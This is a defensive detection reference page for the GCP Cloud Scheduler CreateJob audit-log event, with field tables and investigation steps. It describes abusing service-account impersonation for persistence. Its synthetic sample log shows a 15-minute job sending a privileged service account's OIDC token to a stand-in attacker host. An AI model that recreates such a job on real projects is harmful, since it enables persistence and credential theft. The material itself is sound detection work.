---
title: CloudScheduler.CreateJob
description: "Creates a recurring Google Cloud Scheduler cron job that triggers HTTP endpoints or Pub/Sub topics while minting OAuth/OIDC tokens as a designated Service Account."
tactics:
  - persistence
  - execution
  - privilege-escalation
techniques:
  - T1053
  - T1548.005
csp: GCP
service: GCP - Cloud Scheduler
tags: ["GCP", "Cloud Scheduler"]
reviewNote: "Full audit reviewed: November 30, 2026 (Google Cloud docs & MITRE ATT&CK v19.1). Sample is synthetic; CloudScheduler.CreateJob request.job.httpTarget serialization awaits lab capture."
---

### Event

Creates a scheduled cron job (`google.cloud.scheduler.v1.CloudScheduler.CreateJob`) that periodically invokes an HTTP endpoint (`httpTarget`), Pub/Sub topic (`pubsubTarget`), or App Engine target on a configured cron `schedule`. Critically, `httpTarget` supports `oauthToken.serviceAccountEmail` (strictly restricted by GCP to `*.googleapis.com` API endpoints; external URIs fail with `INVALID_ARGUMENT`) and `oidcToken.serviceAccountEmail` (which mints a signed Google OIDC ID token with a configurable `audience` and sends it in the `Authorization: Bearer ...` header to any configured HTTPS URI, including external endpoints).

### Security Context

Cloud Scheduler is a remarkably clean cloud persistence, scheduled execution, and privilege-escalation primitive (`T1053`, `T1548.005`)—GCP's counterpart to AWS EventBridge `PutRule` + `PutTargets`. An adversary with `cloudscheduler.jobs.create` and `iam.serviceAccounts.actAs` on a privileged service account can either point `httpTarget.uri` at a `*.googleapis.com` REST API using `oauthToken` to execute recurring privileged API calls directly as that service account, or point `httpTarget.uri` at an external attacker-controlled HTTPS server using `oidcToken` (with a chosen `audience`) to beacon signed OIDC identity tokens usable against federated external services or IAP/Cloud Run endpoints. Legitimate cron jobs invoke internal Cloud Run/Functions URLs, approved `*.googleapis.com` endpoints, or Pub/Sub topics, so alert immediately on external non-corporate `httpTarget.uri` domains paired with `oidcToken` or sensitive `*.googleapis.com` IAM/Compute/Secret Manager URLs paired with `oauthToken`.

### Log Source

Google Cloud Audit Logs (**Admin Activity**, always enabled, `cloudaudit.googleapis.com%2Factivity`) with `protoPayload.serviceName: cloudscheduler.googleapis.com` and `protoPayload.methodName: google.cloud.scheduler.v1.CloudScheduler.CreateJob` (also monitor `UpdateJob` and `RunJob`).

### Key Fields

| Field | Investigation value |
| --- | --- |
| `protoPayload.methodName` | Scheduled job creation (`google.cloud.scheduler.v1.CloudScheduler.CreateJob`; also watch `UpdateJob`). |
| `protoPayload.authenticationInfo.principalEmail` | Caller creating the cron job; verify against CI/CD or authorized platform engineers. |
| `protoPayload.request.job.httpTarget.uri` | Target HTTPS URL invoked on schedule—alert on external non-corporate domains or sensitive `*.googleapis.com` admin APIs. |
| `protoPayload.request.job.httpTarget.oidcToken` / `oauthToken` | Identifies `serviceAccountEmail` (`oidcToken` with `audience` for external/Cloud Run/IAP targets; `oauthToken` strictly for `*.googleapis.com` APIs). |
| `protoPayload.request.job.schedule` | Cron cadence (for example, `*/15 * * * *`) controlling beacon/execution frequency. |
| `protoPayload.requestMetadata.callerIp` | Source IP submitting the job creation; correlate with `callerSuppliedUserAgent`. |

### What to Investigate

1. Inspect `request.job.httpTarget.uri` alongside `oidcToken.serviceAccountEmail` / `oidcToken.audience` (external non-corporate domains indicate token beaconing or unauthorized outbound callbacks) and `oauthToken.serviceAccountEmail` (sensitive `*.googleapis.com` control-plane URLs indicate scheduled privileged API execution).
2. Check whether `iam.serviceAccounts.actAs` was used to escalate into a higher-privilege service account (correlate [ActAs](/events/gcp-iam-serviceaccounts-actas/) and [GenerateIdToken](/events/gcp-iamcredentials-generateidtoken/)).
3. Inspect companion serverless targets invoked by Scheduler or Pub/Sub: [Cloud Functions](/events/gcp-cloudfunctions-createfunction/), [Cloud Run](/events/gcp-run-services-create/), and [Eventarc triggers](/events/gcp-eventarc-createtrigger/).
4. Delete unauthorized Scheduler jobs (`DeleteJob`), audit Cloud Audit Logs for API calls made by `serviceAccountEmail` from external IPs, and restrict `cloudscheduler.jobs.create` + `iam.serviceAccounts.actAs`.

### Sample Event

**Synthetic scenario.** `draco@fantasticlogs.cloud` creates a Cloud Scheduler job (`sync-token-beacon`) firing every 15 minutes against an external HTTPS endpoint while attaching an `oidcToken` for privileged service account `terraform-admin@fantasticlogs-prod.iam.gserviceaccount.com` (for direct Google API invocation on `*.googleapis.com`, `oauthToken` would be used instead). Exact `request.job` field serialization remains unverified against a live lab capture.

```json
{
  "protoPayload": {
    "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
    "authenticationInfo": {
      "principalEmail": "draco@fantasticlogs.cloud"
    },
    "requestMetadata": {
      "callerIp": "203.0.113.66",
      "callerSuppliedUserAgent": "google-cloud-sdk gcloud/515.0.0 command/gcloud.scheduler.jobs.create.http python/3.12.7 Linux/6.8.0-1015-gcp",
      "requestAttributes": {
        "time": "2026-04-16T10:10:22.110000000Z",
        "auth": {}
      },
      "destinationAttributes": {}
    },
    "serviceName": "cloudscheduler.googleapis.com",
    "methodName": "google.cloud.scheduler.v1.CloudScheduler.CreateJob",
    "authorizationInfo": [
      {
        "resource": "projects/fantasticlogs-prod/locations/us-central1",
        "permission": "cloudscheduler.jobs.create",
        "granted": true
      },
      {
        "resource": "projects/-/serviceAccounts/terraform-admin@fantasticlogs-prod.iam.gserviceaccount.com",
        "permission": "iam.serviceAccounts.actAs",
        "granted": true
      }
    ],
    "resourceName": "projects/fantasticlogs-prod/locations/us-central1/jobs/sync-token-beacon",
    "request": {
      "@type": "type.googleapis.com/google.cloud.scheduler.v1.CreateJobRequest",
      "parent": "projects/fantasticlogs-prod/locations/us-central1",
      "job": {
        "name": "projects/fantasticlogs-prod/locations/us-central1/jobs/sync-token-beacon",
        "schedule": "*/15 * * * *",
        "httpTarget": {
          "uri": "https://collector.malfoy-c2.example/ingest",
          "httpMethod": "POST",
          "oidcToken": {
            "serviceAccountEmail": "terraform-admin@fantasticlogs-prod.iam.gserviceaccount.com",
            "audience": "https://collector.malfoy-c2.example/ingest"
          }
        }
      }
    },
    "status": {}
  },
  "insertId": "evt030000000004",
  "resource": {
    "type": "audited_resource",
    "labels": {
      "project_id": "fantasticlogs-prod",
      "method": "google.cloud.scheduler.v1.CloudScheduler.CreateJob",
      "service": "cloudscheduler.googleapis.com"
    }
  },
  "timestamp": "2026-04-16T10:10:22.340000Z",
  "severity": "NOTICE",
  "logName": "projects/fantasticlogs-prod/logs/cloudaudit.googleapis.com%2Factivity",
  "receiveTimestamp": "2026-04-16T10:10:22.710000Z"
}
```

### Sources

- [Google Cloud Scheduler API: CreateJob](https://cloud.google.com/scheduler/docs/reference/rpc/google.cloud.scheduler.v1#createjobrequest)
- [Cloud Scheduler: Use authentication with HTTP targets](https://cloud.google.com/scheduler/docs/http-target-auth)
- [MITRE ATT&CK T1053](https://attack.mitre.org/techniques/T1053/)
- [MITRE ATT&CK T1548.005](https://attack.mitre.org/techniques/T1548/005/)
